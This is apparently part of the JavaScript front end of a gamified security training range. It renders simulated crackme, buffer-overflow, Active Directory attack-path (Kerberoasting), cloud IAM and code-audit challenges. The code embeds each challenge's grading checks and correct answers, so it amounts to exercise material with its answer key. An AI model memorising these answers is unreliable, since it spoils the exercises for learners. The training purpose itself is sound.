      for (var j = 0; j < cs.length; j++) cs[j].addEventListener("click", function () {
        var id = this.getAttribute("data-tli");
        if (picks.indexOf(id) < 0) picks.push(id);
        uiTemp.picks = picks;
        renderTrack();
      });
      document.getElementById("tl-clr").addEventListener("click", function () { uiTemp.picks = []; renderTrack(); });
      document.getElementById("tl-chk").addEventListener("click", function () {
        if (picks.join("") === r.order.join("")) markSolved(r);
        else { uiTemp.status = "Out of order — compare timestamps carefully (HH:MM:SS)."; uiTemp.statusCls = "err"; renderTrack(); }
      });
    }
  }

  /* ---- TRACK 6: REVERSE / CRACKME ---- */
  function renderRev(stage, r) {
    var xorBox = r.xorHelper
      ? '<div class="bs-rv-box"><div class="bs-rv-sec">XOR 0x2A SCRATCH DECODER</div><div class="bs-rv-row"><input id="rv-xh" class="bs-rv-in" style="flex:1" value="' + esc(uiTemp.xh || REV2_ENC.join(", ")) + '" /><button id="rv-xd" class="bs-rv-btn">XOR WITH 0x2A</button></div><div class="bs-rv-status ok">' + esc(uiTemp.xout || "") + '</div></div>'
      : '';
    var stackVis = r.mode === "overflow"
      ? '<div class="bs-stack-bar"><div class="bs-stack-buf">pass[8]: ' + esc((uiTemp.inVal || "").slice(0, 8) || "(empty)") + '</div><div class="bs-stack-adm' + ((uiTemp.inVal || "").length > 8 ? " is-pwned" : "") + '">is_admin = ' + ((uiTemp.inVal || "").length > 8 ? "0x41... (NON-ZERO!)" : "0") + '</div></div>'
      : '';

    stage.innerHTML =
      '<div class="bs-rv-sec">DECOMPILED C PSEUDOCODE</div>' +
      '<pre class="bs-rv-pre">' + esc(r.code) + '</pre>' +
      stackVis +
      xorBox +
      '<div class="bs-rv-box"><div class="bs-rv-sec">BINARY RUNNER</div><div class="bs-rv-row"><input id="rv-in" class="bs-rv-in" style="flex:1" value="' + esc(uiTemp.inVal || "") + '" placeholder="' + esc(r.placeholder) + '" /><button id="rv-run" class="bs-rv-btn primary">RUN ./crackme</button></div><div class="bs-rv-status ' + esc(uiTemp.statusCls || "") + '">' + esc(uiTemp.status || "") + '</div></div>';

    if (r.xorHelper) {
      document.getElementById("rv-xd").addEventListener("click", function () {
        var raw = document.getElementById("rv-xh").value;
        uiTemp.xh = raw;
        var toks = raw.match(/0x[0-9a-fA-F]+/g) || [];
        var dec = toks.map(function (t) { return String.fromCharCode(parseInt(t, 16) ^ 0x2a); }).join("");
        uiTemp.xout = "Decoded: " + dec;
        renderTrack();
      });
    }
    document.getElementById("rv-run").addEventListener("click", function () {
      var v = document.getElementById("rv-in").value;
      uiTemp.inVal = v;
      if (r.mode === "overflow") {
        if (v.length > 8) markSolved(r, "ADMIN SHELL UNLOCKED — pass[8] overflowed into is_admin!");
        else { uiTemp.status = "is_admin is still 0 (length " + v.length + "/8). Send more than 8 bytes."; uiTemp.statusCls = "err"; renderTrack(); }
      } else {
        if (r.checkFn(v)) markSolved(r, "ACCESS GRANTED!");
        else { uiTemp.status = r.failMsg; uiTemp.statusCls = "err"; renderTrack(); }
      }
    });
  }

  /* ---- TRACK 7: AD ATTACK PATHS (MINI BLOODHOUND SVG) ---- */
  function renderAd(stage, r) {
    var nodeMap = {};
    r.nodes.forEach(function (n) { nodeMap[n.id] = n; });
    var selNode = uiTemp.selNode || null;
    var selEdge = uiTemp.selEdge || null;
    var revoked = state.progress[r.id] && state.progress[r.id].revoked;
    var picks = (state.progress[r.id] && state.progress[r.id].picks) || [];

    var edgeSvg = r.edges.map(function (e) {
      var a = nodeMap[e.from], b = nodeMap[e.to];
      var mx = (a.x + b.x) / 2, my = (a.y + b.y) / 2;
      var isRev = revoked === e.id;
      var isSel = selEdge === e.id;
      var col = isRev ? "#4ade80" : (isSel ? "#38bdf8" : (e.crit ? "#e11d48" : "#64748b"));
      return '<g class="bs-ad-edge" data-edge="' + e.id + '">' +
        '<line x1="' + a.x + '" y1="' + a.y + '" x2="' + b.x + '" y2="' + b.y + '" stroke="' + col + '" stroke-width="' + (isSel ? 4 : 2.5) + '" stroke-dasharray="' + (isRev ? "6,5" : "none") + '" />' +
        '<rect x="' + (mx - 38) + '" y="' + (my - 11) + '" width="76" height="18" rx="3" fill="#0c0913" stroke="' + col + '" stroke-width="1" />' +
        '<text x="' + mx + '" y="' + (my + 2) + '" text-anchor="middle" font-size="9" font-weight="bold" fill="' + col + '">' + (isRev ? "REVOKED" : esc(e.lbl)) + '</text>' +
      '</g>';
    }).join("");

    var nodeSvg = r.nodes.map(function (n) {
      var isSel = selNode === n.id;
      var isPick = picks.indexOf(n.id) >= 0;
      var stroke = isPick ? "#4ade80" : (isSel ? "#38bdf8" : (n.kind === "DC" ? "#f5c542" : "#e4e4e7"));
      return '<g class="bs-ad-node" data-node="' + n.id + '">' +
        '<circle cx="' + n.x + '" cy="' + n.y + '" r="24" fill="#14121b" stroke="' + stroke + '" stroke-width="' + (isSel || isPick ? 3 : 1.5) + '" />' +
        '<text x="' + n.x + '" y="' + (n.y + 3) + '" text-anchor="middle" font-size="8.5" font-weight="bold" fill="#fff">' + esc(n.kind) + '</text>' +
        '<text x="' + n.x + '" y="' + (n.y + 39) + '" text-anchor="middle" font-size="10" fill="' + stroke + '">' + esc(n.lbl) + '</text>' +
      '</g>';
    }).join("");

    var info = "Click any node or edge arrow above to inspect attributes.";
    var actionBtn = "";
    if (selNode && nodeMap[selNode]) {
      info = "[" + nodeMap[selNode].kind + "] " + nodeMap[selNode].lbl + "\n" + nodeMap[selNode].info;
      if (r.mode === "ad_find") actionBtn = '<button id="ad-act" class="bs-rv-btn primary">MARK NODE IN CHAIN</button>';
      if (r.mode === "ad_spn") actionBtn = '<button id="ad-act" class="bs-rv-btn primary">REQUEST TGS (KERBEROAST)</button>';
    } else if (selEdge) {
      var eo = r.edges.filter(function (x) { return x.id === selEdge; })[0];
      if (eo) {
        info = "EDGE: " + eo.from + " --[" + eo.lbl + "]--> " + eo.to;
        if (r.mode === "ad_cut") actionBtn = '<button id="ad-act" class="bs-rv-btn warn">REVOKE THIS EDGE</button>';
      }
    }

    stage.innerHTML =
      '<div class="bs-ad-wrap"><svg class="bs-ad-svg" viewBox="0 0 600 250">' + edgeSvg + nodeSvg + '</svg></div>' +
      '<div class="bs-rv-box"><div class="bs-rv-sec">GRAPH INSPECTOR</div><pre class="bs-rv-pre">' + esc(info) + '</pre><div class="bs-rv-row">' + actionBtn + '<span class="bs-rv-status ' + esc(uiTemp.statusCls || "") + '">' + esc(uiTemp.status || "") + '</span></div></div>';

    var ns = stage.querySelectorAll("[data-node]");
    for (var i = 0; i < ns.length; i++) ns[i].addEventListener("click", function () { uiTemp.selNode = this.getAttribute("data-node"); uiTemp.selEdge = null; renderTrack(); });
    var es = stage.querySelectorAll("[data-edge]");
    for (var j = 0; j < es.length; j++) es[j].addEventListener("click", function () { uiTemp.selEdge = this.getAttribute("data-edge"); uiTemp.selNode = null; renderTrack(); });

    var act = document.getElementById("ad-act");
    if (act) {
      act.addEventListener("click", function () {
        if (!state.progress[r.id]) state.progress[r.id] = { picks: [] };
        if (r.mode === "ad_find" && selNode) {
          if (r.targetNodes.indexOf(selNode) >= 0) {
            if (state.progress[r.id].picks.indexOf(selNode) < 0) state.progress[r.id].picks.push(selNode);
            saveState();
            if (state.progress[r.id].picks.length >= r.targetNodes.length) { markSolved(r); return; }
            uiTemp.status = "Nice! Marked " + selNode + ". Now select the remaining target node."; uiTemp.statusCls = "ok";
          } else {
            uiTemp.status = selNode + " is not the GenericAll target/DC crown jewel."; uiTemp.statusCls = "err";
          }
          renderTrack();
        } else if (r.mode === "ad_spn" && selNode) {
          if (selNode === r.targetSpn) markSolved(r, "TGS hash captured for svc_sql (offline cracking ready)!");
          else { uiTemp.status = selNode + " has no roastable SPN."; uiTemp.statusCls = "err"; renderTrack(); }
        } else if (r.mode === "ad_cut" && selEdge) {
          if (selEdge === r.targetEdge) {
            state.progress[r.id].revoked = selEdge;
            saveState();
            markSolved(r, "Edge revoked! guest_vpn can no longer reach Domain Admins.");
          } else {
            uiTemp.status = "Revoking that edge either doesn't isolate guest_vpn or breaks legitimate ops/HR."; uiTemp.statusCls = "err";
            renderTrack();
          }
        }
      });
    }
  }

  /* ---- TRACK 8: CLOUD & IAM ---- */
  function renderCloud(stage, r) {
    if (r.mode === "bucket") {
      var blk = Boolean(state.progress[r.id] && state.progress[r.id].blk);
      stage.innerHTML =
        '<div class="bs-rv-sec">BS-CLOUD // STORAGE BUCKETS</div>' +
        '<div class="bs-rv-tblwrap"><table class="bs-rv-tbl"><thead><tr><th>BUCKET</th><th>ACCESS</th><th>OBJECTS</th><th>ACTION</th></tr></thead><tbody>' +
          '<tr><td>bs-assets-cdn</td><td style="color:#f5c542;">PUBLIC (expected)</td><td>logo.svg, app.css</td><td><span class="bs-r-badge">CDN OK</span></td></tr>' +
          '<tr><td>bs-web-logs</td><td style="color:#4ade80;">PRIVATE</td><td>access_2026.log</td><td><span class="bs-r-badge easy">SAFE</span></td></tr>' +
          '<tr class="is-flag"><td>bs-prod-backups</td><td style="color:' + (blk ? "#4ade80" : "#f87171") + ';">' + (blk ? "PRIVATE (BLOCKED)" : "PUBLIC READ!") + '</td><td>.env.bak, db_dump.sql</td><td><button id="cl-blk" class="bs-rv-btn ' + (blk ? "ok" : "warn") + '">' + (blk ? "PUBLIC BLOCKED" : "BLOCK PUBLIC ACCESS") + '</button></td></tr>' +
        '</tbody></table></div>' +
        '<div class="bs-rv-status ' + esc(uiTemp.statusCls || "") + '">' + esc(uiTemp.status || "") + '</div>';
      document.getElementById("cl-blk").addEventListener("click", function () {
        state.progress[r.id] = { blk: true }; saveState(); markSolved(r, "bs-prod-backups locked down!");
      });
    } else if (r.mode === "iam") {
      var opts = [
        { k: "a", t: '{ "Effect": "Allow", "Action": "iam:*", "Resource": "*" }' },
        { k: "b", t: '{ "Effect": "Allow", "Action": ["s3:GetObject"], "Resource": "arn:bs:s3:::bs-app-static/*" }' },
        { k: "c", t: '{ "Effect": "Allow", "Action": ["s3:*"], "Resource": "*" }' }
      ];
      stage.innerHTML =
        '<div class="bs-rv-sec">CURRENT OVERLY BROAD POLICY (InternAppRole)</div>' +
        '<pre class="bs-rv-pre" style="color:#fca5a5;">{ "Effect": "Allow", "Action": "*", "Resource": "*" }</pre>' +
        '<div class="bs-rv-sec">SELECT LEAST-PRIVILEGE REPLACEMENT</div>' +
        opts.map(function (o) {
          return '<button type="button" class="bs-patch-opt' + (uiTemp.iam === o.k ? " is-sel" : "") + '" data-ik="' + o.k + '">' + esc(o.t) + '</button>';
        }).join("") +
        '<div class="bs-rv-row"><button id="cl-iam" class="bs-rv-btn primary">APPLY POLICY</button><span class="bs-rv-status ' + esc(uiTemp.statusCls || "") + '">' + esc(uiTemp.status || "") + '</span></div>';
      var is = stage.querySelectorAll("[data-ik]");
      for (var i = 0; i < is.length; i++) is[i].addEventListener("click", function () { uiTemp.iam = this.getAttribute("data-ik"); renderTrack(); });
      document.getElementById("cl-iam").addEventListener("click", function () {
        if (uiTemp.iam === "b") markSolved(r, "Least-privilege IAM policy applied!");
        else { uiTemp.status = "Still grants wildcard permissions — pick read-only s3:GetObject on bs-app-static/*."; uiTemp.statusCls = "err"; renderTrack(); }
      });
    } else if (r.mode === "sg") {
      var cidr = uiTemp.cidr != null ? uiTemp.cidr : "0.0.0.0/0";
      stage.innerHTML =
        '<div class="bs-rv-sec">SECURITY GROUP // sg-prod-web-01</div>' +
        '<div class="bs-rv-tblwrap"><table class="bs-rv-tbl"><thead><tr><th>PORT</th><th>PROTO</th><th>SOURCE CIDR</th><th>STATUS</th></tr></thead><tbody>' +
          '<tr><td>443</td><td>TCP</td><td>0.0.0.0/0</td><td style="color:#4ade80;">Public HTTPS OK</td></tr>' +
          '<tr class="is-flag"><td>22 (SSH)</td><td>TCP</td><td><input id="cl-cidr" class="bs-rv-in" style="width:150px;" value="' + esc(cidr) + '" /></td><td style="color:' + (cidr === "10.10.10.0/24" ? "#4ade80" : "#f87171") + ';">' + (cidr === "10.10.10.0/24" ? "VPN Only" : "EXPOSED") + '</td></tr>' +
          '<tr><td>5432</td><td>TCP</td><td>10.10.20.0/24</td><td style="color:#4ade80;">Internal DB OK</td></tr>' +
        '</tbody></table></div>' +
        '<div class="bs-rv-row"><button id="cl-sg" class="bs-rv-btn primary">SAVE RULE</button><span class="bs-rv-status ' + esc(uiTemp.statusCls || "") + '">' + esc(uiTemp.status || "") + '</span></div>';
      document.getElementById("cl-sg").addEventListener("click", function () {
        var v = (document.getElementById("cl-cidr").value || "").trim();
        uiTemp.cidr = v;
        if (v === "10.10.10.0/24") markSolved(r, "SSH locked to management VPN 10.10.10.0/24!");
        else { uiTemp.status = "Restrict SSH source CIDR strictly to 10.10.10.0/24."; uiTemp.statusCls = "err"; renderTrack(); }
      });
    }
  }

  /* ---- TRACK 9: SECURE CODE AUDIT ---- */
  function renderAudit(stage, r) {
    var selLn = uiTemp.selLn || 0;
    var selPt = uiTemp.selPt != null ? uiTemp.selPt : -1;
    var codeHtml = r.lines.map(function (ln, idx) {
      var lnNo = idx + 1;
      return '<div class="bs-code-line' + (selLn === lnNo ? " is-sel" : "") + '" data-ln="' + lnNo + '"><span class="bs-code-ln">' + lnNo + '</span><span>' + esc(ln) + '</span></div>';
    }).join("");
    var patchHtml = r.patches.map(function (pt, idx) {
      return '<button type="button" class="bs-patch-opt' + (selPt === idx ? " is-sel" : "") + '" data-pt="' + idx + '">' + esc(pt) + '</button>';
    }).join("");

    stage.innerHTML =
      '<div class="bs-rv-sec">STEP 1: CLICK THE VULNERABLE LINE</div>' +
      '<div class="bs-code-wrap">' + codeHtml + '</div>' +
      '<div class="bs-rv-sec">STEP 2: SELECT THE SECURE PATCH</div>' +
      patchHtml +
      '<div class="bs-rv-row"><button id="au-sub" class="bs-rv-btn primary">SUBMIT AUDIT</button><span class="bs-rv-status ' + esc(uiTemp.statusCls || "") + '">' + esc(uiTemp.status || ("Selected line: " + (selLn || "none"))) + '</span></div>';

    var lns = stage.querySelectorAll("[data-ln]");
    for (var i = 0; i < lns.length; i++) lns[i].addEventListener("click", function () { uiTemp.selLn = parseInt(this.getAttribute("data-ln"), 10); renderTrack(); });
    var pts = stage.querySelectorAll("[data-pt]");
    for (var j = 0; j < pts.length; j++) pts[j].addEventListener("click", function () { uiTemp.selPt = parseInt(this.getAttribute("data-pt"), 10); renderTrack(); });
    document.getElementById("au-sub").addEventListener("click", function () {
      if (uiTemp.selLn === r.vulnLine && uiTemp.selPt === r.correctOpt) markSolved(r, "Vuln & patch verified!");
      else if (uiTemp.selLn !== r.vulnLine) { uiTemp.status = "Wrong line — look closely at where untrusted input hits a dangerous sink."; uiTemp.statusCls = "err"; renderTrack(); }
      else { uiTemp.status = "Right line, unsafe patch — choose the option that prevents the bug class completely."; uiTemp.statusCls = "err"; renderTrack(); }
    });
  }

  function routeFromHash() {
    var h = (location.hash || "").replace(/^#/, "").trim().toLowerCase();
    if (!h || h === "hub") showHub(false);
    else if (getTrack(h)) openTrack(h, null, false);
    else showHub(false);
  }

  function boot() {
    ensureContainers();
    routeFromHash();
    syncNavGap();
    window.addEventListener("resize", syncNavGap);
    window.addEventListener("hashchange", routeFromHash);
    setTimeout(function () {
      ensureContainers();
      updateLinuxBarXp();
      if (document.body.classList.contains("bs-range-hub-open")) renderHub();
      syncNavGap();
    }, 260);
  }

  if (document.readyState === "loading") document.addEventListener("DOMContentLoaded", boot);
  else boot();
  window.addEventListener("load", function () {
    ensureContainers();
    updateLinuxBarXp();
    syncNavGap();
  });
})();